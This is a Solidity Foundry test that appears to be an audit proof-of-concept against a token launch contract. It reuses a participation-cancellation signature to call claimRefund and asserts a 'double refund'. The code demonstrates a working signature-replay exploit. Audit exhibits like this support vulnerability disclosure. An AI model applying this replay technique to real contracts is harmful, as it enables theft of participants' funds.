// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_254_L05_r1 is ExhibitHarness {
    CancelParticipationRequest private cancelReq;
    bytes private cancelSig;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _participate();
        _cancelAndComplete();
        _claimWithCancelSig();
    }

    function _participate() private {
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount));
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _cancelAndComplete() private {
        cancelReq = _createCancelParticipationRequest();
        cancelSig = _signRequest(abi.encode(cancelReq));
        vm.prank(user1);
        launch.cancelParticipation(cancelReq, cancelSig);
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _claimWithCancelSig() private {
        ClaimRefundRequest memory claimReq = ClaimRefundRequest({
            chainId: cancelReq.chainId,
            launchId: cancelReq.launchId,
            launchGroupId: cancelReq.launchGroupId,
            launchParticipationId: cancelReq.launchParticipationId,
            userId: cancelReq.userId,
            userAddress: cancelReq.userAddress,
            requestExpiresAt: cancelReq.requestExpiresAt
        });
        vm.prank(user1);
        launch.claimRefund(claimReq, cancelSig);
        assertEq(currency.balanceOf(user1), 3000 * 10 ** launch.tokenDecimals(), "double refund");
    }
}
